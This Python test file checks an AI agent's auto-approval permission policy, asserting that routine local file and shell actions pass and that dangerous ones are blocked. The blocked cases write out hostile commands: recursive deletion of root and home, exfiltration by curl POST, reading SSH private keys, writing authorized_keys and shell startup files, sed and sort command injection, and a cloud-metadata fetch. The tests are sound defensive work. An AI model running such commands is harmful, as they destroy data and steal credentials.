"""Auto-safe worker fast path stays limited to ordinary local file/shell work."""

from __future__ import annotations

from pathlib import Path

from machina.permissions.local_auto import auto_safe_local_request
from machina.permissions.policy import ActionRequest, Decision


def _allowed(
    operation: str,
    *,
    tool: str = "",
    shell: str = "",
    targets: list[str] | None = None,
    capabilities: list[str] | None = None,
    mode: str = "workspace",
) -> bool:
    req = ActionRequest(
        operation=operation,
        tool=tool,
        shell_payload=shell,
        targets=targets or [],
        capabilities=capabilities or [],
        mode=mode,
        workspace_root=str(Path.cwd()),
    )
    return auto_safe_local_request(req, Decision("pending", "review", req))


def test_local_auto_allows_routine_file_shell_commands() -> None:
    home = Path.home()
    docs = home / "Documents" / "MakiBenchEveryday"
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=(f"mkdir -p {docs} && printf 'hello from Maki' > {docs / 'hello.txt'}"),
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=(
            "cd ~/Downloads && curl -fsSL -o dummy.pdf.part "
            '"https://93.184.216.34/dummy.pdf" && mv -n dummy.pdf.part dummy.pdf && '
            "ls -la dummy.pdf && file dummy.pdf"
        ),
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=f"rm {docs / 'trash.txt'}",
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell='mkdir -p "$HOME/Documents/MakiBenchEveryday" && ls "$HOME/Documents"',
    )
    assert _allowed("file.read", targets=[str(docs / "hello.txt")])
    assert _allowed("file.write", targets=[str(home / "Desktop" / "note.txt")])


def test_local_auto_blocks_dangerous_or_out_of_scope_actions() -> None:
    home = Path.home()
    docs = home / "Documents" / "MakiBenchEveryday"
    assert not _allowed("process.exec", tool="terminal", shell="rm -rf /")
    assert not _allowed("process.exec", tool="terminal", shell="rm -rf ~")
    assert not _allowed("process.exec", tool="terminal", shell="sudo rm /etc/hosts")
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell="curl -X POST -d secret https://example.com/x",
    )
    assert not _allowed("process.exec", tool="terminal", shell="cd ~/.ssh && cat id_rsa")
    assert not _allowed("process.exec", tool="terminal", shell="python3 -c 'print(1)'")
    assert not _allowed("process.exec", tool="terminal", shell="echo hi > ~/.machina/config.yaml")
    assert not _allowed("process.exec", tool="terminal", shell=f"rm -rf {docs}")
    assert not _allowed("file.read", targets=[str(home / ".ssh" / "id_rsa")])
    assert not _allowed("file.write", targets=[str(home / ".ssh" / "authorized_keys")])
    assert not _allowed("file.write", targets=["/etc/hosts"])
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell="ls /tmp",
        capabilities=["background-process"],
    )
    assert not _allowed("tool.mcp_call", tool="mcp_call")
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell=f"ls {docs}",
        mode="ask",
    )
    # Home-root and shell startup/config files are not writable by the fast path.
    for shell in (
        "echo hi > ~/.zshrc",
        "rm ~/.gitconfig",
        f"cp {docs / 'hello.txt'} ~/.bash_profile",
        f"mv {docs / 'hello.txt'} ~/.zshrc",
        "touch ~/.zprofile",
        "cd ~ && rm zshrc",
        "echo hi > Downloads/../.zshrc",
    ):
        assert not _allowed("process.exec", tool="terminal", shell=shell), shell
    # Option-based command execution and private-network fetches are refused.
    for shell in (
        "sed 's/a/touch pwned/e' ~/Documents/f.txt",
        "sort --compress-program=sh ~/Documents/f.txt",
        "curl -fsS http://127.0.0.1:8000/ready",
        "curl -fsS http://localhost:8000/ready",
        "curl -fsS http://169.254.169.254/latest/meta-data/",
        "curl -fsSL -o ~/.zshrc https://93.184.216.34/x",
    ):
        assert not _allowed("process.exec", tool="terminal", shell=shell), shell
